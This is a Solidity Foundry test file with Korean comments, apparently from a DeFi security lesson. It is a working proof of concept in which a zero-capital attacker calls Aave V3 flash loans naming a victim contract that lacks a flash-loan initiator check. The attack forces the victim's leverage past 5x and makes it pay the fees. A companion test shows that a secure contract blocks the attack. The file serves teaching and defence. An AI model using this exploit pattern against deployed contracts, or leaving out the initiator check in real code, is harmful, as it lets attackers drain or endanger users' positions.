// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console} from "forge-std/Test.sol";
import {VulnerableLeverage} from "../../../../src/defi/aave/advanced/VulnerableLeverage.sol";
import {AaveV3LeverageAdvanced} from "../../../../src/defi/aave/advanced/AaveV3LeverageAdvanced.sol";
import {IERC20} from "../../../../src/defi/common/DeFiBase.sol";
import {IAaveV3Pool, IAaveOracle} from "../../../../src/defi/interfaces/IAave.sol";

/// @notice 3단계 ⑧ initiator 검사가 빠진 플래시론 수신자를 공격하는 PoC.
contract VulnerableLeverageTest is Test {
    uint256 internal constant FORK_BLOCK = 26_375_000;
    address internal constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    IAaveV3Pool internal constant POOL = IAaveV3Pool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
    IAaveOracle internal constant ORACLE = IAaveOracle(0x54586bE62E3c3580375aE3723C145253060Ca0C2);
    uint256 internal constant INITIAL = 2 ether;

    address internal victimOwner = _keylessAddress("advanced.vuln.victim");
    address internal safeOwner = _keylessAddress("advanced.vuln.safe");
    address internal attacker = _keylessAddress("advanced.vuln.attacker");

    VulnerableLeverage internal victim;
    AaveV3LeverageAdvanced internal safe;

    function _keylessAddress(string memory label) internal pure returns (address) {
        return address(uint160(uint256(keccak256(bytes(label)))));
    }

    function _fork() internal {
        vm.createSelectFork(vm.envOr("MAINNET_RPC_URL", string("https://eth.drpc.org")), FORK_BLOCK);
    }

    function setUp() public {
        _fork();
        vm.label(attacker, "attacker");

        // 취약한 계약과 안전한 계약에 각각 2 ETH, 3배 포지션을 연다.
        vm.prank(victimOwner);
        victim = new VulnerableLeverage();
        deal(victimOwner, INITIAL);
        vm.prank(victimOwner);
        victim.openLeverageWithFlash{value: INITIAL}(1e18);

        vm.prank(safeOwner);
        safe = new AaveV3LeverageAdvanced();
        deal(safeOwner, INITIAL);
        vm.prank(safeOwner);
        safe.openLeverageWithFlash{value: INITIAL}(1e18);
    }

    function _hf(address who) internal view returns (uint256 hf) {
        (,,,,, hf) = POOL.getUserAccountData(who);
    }

    /// @dev 피해자가 지금 더 빌릴 수 있는 한도 (WETH).
    function _availableWeth(address who) internal view returns (uint256) {
        (,, uint256 availableBase,,,) = POOL.getUserAccountData(who);
        return availableBase * 1e18 / ORACLE.getAssetPrice(WETH);
    }

    /// @dev 공격 1회: 피해자를 receiver 로 지정한 플래시론. data 의 minHealthFactor 는 0.
    ///      피해자는 받은 WETH 를 담보로 넣고 그만큼 + 수수료를 빌린다.
    ///      빌릴 수 있는 최대치: 담보가 amount 늘면 한도도 0.81·amount 늘므로
    ///        amount·1.0005 ≤ 한도 + 0.81·amount   →   amount ≤ 한도 / 0.1905
    ///      여유를 두고 한도의 5배씩 건다.
    function _attackOnce(address target) internal {
        uint256 amount = _availableWeth(target) * 5;
        vm.prank(attacker);
        POOL.flashLoanSimple(target, WETH, amount, abi.encode(uint256(0)), 0);
    }

    /// @dev 공격자는 자금 0 으로 피해자의 레버리지를 3배 → 5배 이상으로 키우고 수수료를 물린다.
    function test_Attack_ForcesLeverageAtZeroCost() public {
        assertEq(attacker.balance, 0, "attacker has no ETH");
        assertEq(IERC20(WETH).balanceOf(attacker), 0, "attacker has no WETH");

        uint256 levBefore = victim.leverage();
        uint256 hfBefore = _hf(address(victim));
        uint256 equityBefore = victim.collateralWeth() - victim.debtWeth();

        for (uint256 i = 0; i < 3; i++) {
            _attackOnce(address(victim));
        }

        uint256 levAfter = victim.leverage();
        uint256 hfAfter = _hf(address(victim));
        uint256 equityAfter = victim.collateralWeth() - victim.debtWeth();

        assertGt(levAfter, 5e18, "pushed past 5x");
        assertLt(hfAfter, 1.06e18, "HF pushed close to 1");
        assertLt(equityAfter, equityBefore, "victim paid the premiums");
        assertEq(IERC20(WETH).balanceOf(attacker), 0, "attacker spent nothing");

        console.log("victim leverage before (x1e18):", levBefore);
        console.log("victim leverage after  (x1e18):", levAfter);
        console.log("victim HF before:", hfBefore);
        console.log("victim HF after :", hfAfter);
        console.log("premiums paid by victim (wei):", equityBefore - equityAfter);
    }

    /// @dev 같은 공격이 initiator 를 확인하는 계약에는 통하지 않는다.
    function test_SameAttack_BlockedBySecureContract() public {
        uint256 amount = _availableWeth(address(safe)) * 5;

        vm.prank(attacker);
        vm.expectRevert(AaveV3LeverageAdvanced.FlashNotActive.selector);
        POOL.flashLoanSimple(address(safe), WETH, amount, abi.encode(uint256(0)), 0);

        assertApproxEqRel(safe.leverage(), 3e18, 2e15, "untouched");
    }

    /// @dev 레버리지가 커지면 대출금리 > 예치금리일 때 손실 속도도 커진다. 공격 뒤 1년간의 순자산 변화를 비교한다.
    function test_Attack_AlsoWorsensCarry() public {
        uint256 snap = vm.snapshotState();

        uint256 e0 = victim.collateralWeth() - victim.debtWeth();
        vm.warp(block.timestamp + 365 days);
        int256 changeAt3x = int256(victim.collateralWeth() - victim.debtWeth()) - int256(e0);

        vm.revertToState(snap);
        for (uint256 i = 0; i < 3; i++) {
            _attackOnce(address(victim));
        }
        uint256 e1 = victim.collateralWeth() - victim.debtWeth();
        vm.warp(block.timestamp + 365 days);
        int256 changeAfterAttack = int256(victim.collateralWeth() - victim.debtWeth()) - int256(e1);

        assertLt(changeAfterAttack, changeAt3x, "higher leverage, worse carry");
        console.log("1y equity change at 3x      (wei):");
        console.logInt(changeAt3x);
        console.log("1y equity change after attack (wei):");
        console.logInt(changeAfterAttack);
    }
}
